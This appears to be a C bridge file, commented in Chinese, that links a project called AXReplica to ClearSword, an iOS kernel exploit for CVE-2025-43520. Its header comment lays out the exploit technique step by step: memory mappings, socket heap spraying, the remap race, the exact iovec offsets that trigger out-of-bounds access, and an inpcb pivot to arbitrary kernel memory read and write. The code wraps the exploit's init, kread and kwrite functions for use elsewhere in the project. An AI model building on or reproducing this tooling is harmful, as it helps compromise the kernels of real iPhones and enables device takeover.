//
//  clearsword_bridge.c
//  ClearSword 桥接层
//
//  ═══════════════════════════════════════════════════════════════════
//  这个文件是「AXReplica 内核层」和「ClearSword 漏洞实现」之间的适配器。
//
//  ClearSword 仓库：https://github.com/TheRealClarity/ClearSword
//  覆盖范围：iOS 15.0 ~ 18.7.1（正是你要的 17.0-18.7.1）+ 26.0~26.0.1
//  漏洞：CVE-2025-43520，VFS 竞态（cluster_write_contig / cluster_read_contig）
//
//  ═══════════════════════════════════════════════════════════════════
//  ClearSword 的核心机制（从官方 writeup 提取）：
//
//  1. 建两个临时文件 read_fd / write_fd，都设 F_NOCACHE
//     fcntl(fd, F_NOCACHE, 1);   ← 关键！不设就不会走 contig 路径
//
//  2. 用 IOSurface(PurpleGfxMem) 建物理连续映射
//     CFDictionarySetValue(dict, CFSTR("IOSurfaceMemoryRegion"), CFSTR("PurpleGfxMem"));
//     IOSurfaceRef surface = IOSurfaceCreate(dict);
//     mach_vm_map(...)  拿到用户态映射地址
//
//  3. 分配 1GiB 搜索映射（8 × 128MiB），每页写标记位强制分配物理页
//
//  4. socket 堆喷 + fileport_makeport + proc_info 拿 gencnt 识别 socket
//
//  5. 竞态：
//     主线程：pwritev/preadv 触发 cluster_write_contig
//     副线程：mach_vm_remap 把连续映射换成非连续
//     → pwritev 返回 EINVAL 说明竞态命中
//
//  6. 原语：
//     pwritev = 读（从内存读到文件描述符）
//     preadv  = 写（从文件描述符读到内存）
//     两者都通过 iov_base = pc_address + 0x3f00 触发 OOB
//     iov_len = 0x100 + 0xf00 = 0x1000
//
//  7. 内核地址读写：
//     有了 OOB 物理页原语后
//     → 用 socket 的 inpcb 做「物理页 → 内核对象」的桥
//     → 读 inpcb 里的指针，改成本地映射的地址
//     → 实现任意内核虚拟地址读写
//  ═══════════════════════════════════════════════════════════════════
//

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

// ── ClearSword 的公开接口（weak 声明，缺失也不会编译失败）──

// 初始化：触发漏洞，建立 kernel R/W 原语
extern int  clearsword_init(void) __attribute__((weak));

// 任意内核虚拟地址读
extern int  clearsword_kread(uint64_t kaddr, void *buf, size_t len) __attribute__((weak));

// 任意内核虚拟地址写
extern int  clearsword_kwrite(uint64_t kaddr, const void *buf, size_t len) __attribute__((weak));

// 清理
extern void clearsword_deinit(void) __attribute__((weak));

// 一些 ClearSword 版本可能用的替代命名
extern int  cs_init(void) __attribute__((weak));
extern int  cs_kread(uint64_t, void *, size_t) __attribute__((weak));
extern int  cs_kwrite(uint64_t, const void *, size_t) __attribute__((weak));

// ── 桥接状态 ──
static int g_bridge_ready = 0;
static int g_bridge_kind  = 0;   // 0=未初始化 1=clearsword_* 2=cs_*

// ── 初始化 ──
int CSBridgeInit(void)
{
    if (g_bridge_ready) return 0;

    // 优先用 clearsword_* 命名
    if (clearsword_init) {
        fprintf(stderr, "[CSBridge] 调用 clearsword_init()\n");
        int r = clearsword_init();
        if (r == 0) {
            g_bridge_ready = 1;
            g_bridge_kind = 1;
            fprintf(stderr, "[CSBridge] ✓ clearsword_init 成功\n");
            return 0;
        }
        fprintf(stderr, "[CSBridge] ✗ clearsword_init 返回 %d\n", r);
    }

    // 退化到 cs_* 命名
    if (cs_init) {
        fprintf(stderr, "[CSBridge] 调用 cs_init()\n");
        int r = cs_init();
        if (r == 0) {
            g_bridge_ready = 1;
            g_bridge_kind = 2;
            fprintf(stderr, "[CSBridge] ✓ cs_init 成功\n");
            return 0;
        }
        fprintf(stderr, "[CSBridge] ✗ cs_init 返回 %d\n", r);
    }

    fprintf(stderr, "[CSBridge] ✗ 没找到任何 ClearSword 入口函数\n"
                    "           请确认 ClearSword 的源码已加入工程\n");
    return -1;
}

// ── 读 ──
int CSBridgeRead(uint64_t kaddr, void *buf, size_t len)
{
    if (!g_bridge_ready) return -1;
    if (g_bridge_kind == 1 && clearsword_kread)
        return clearsword_kread(kaddr, buf, len);
    if (g_bridge_kind == 2 && cs_kread)
        return cs_kread(kaddr, buf, len);
    return -1;
}

// ── 写 ──
int CSBridgeWrite(uint64_t kaddr, const void *buf, size_t len)
{
    if (!g_bridge_ready) return -1;
    if (g_bridge_kind == 1 && clearsword_kwrite)
        return clearsword_kwrite(kaddr, buf, len);
    if (g_bridge_kind == 2 && cs_kwrite)
        return cs_kwrite(kaddr, buf, len);
    return -1;
}

// ── 清理 ──
void CSBridgeDeinit(void)
{
    if (!g_bridge_ready) return;
    if (g_bridge_kind == 1 && clearsword_deinit) clearsword_deinit();
    g_bridge_ready = 0;
    g_bridge_kind  = 0;
}

int CSBridgeIsReady(void) { return g_bridge_ready; }
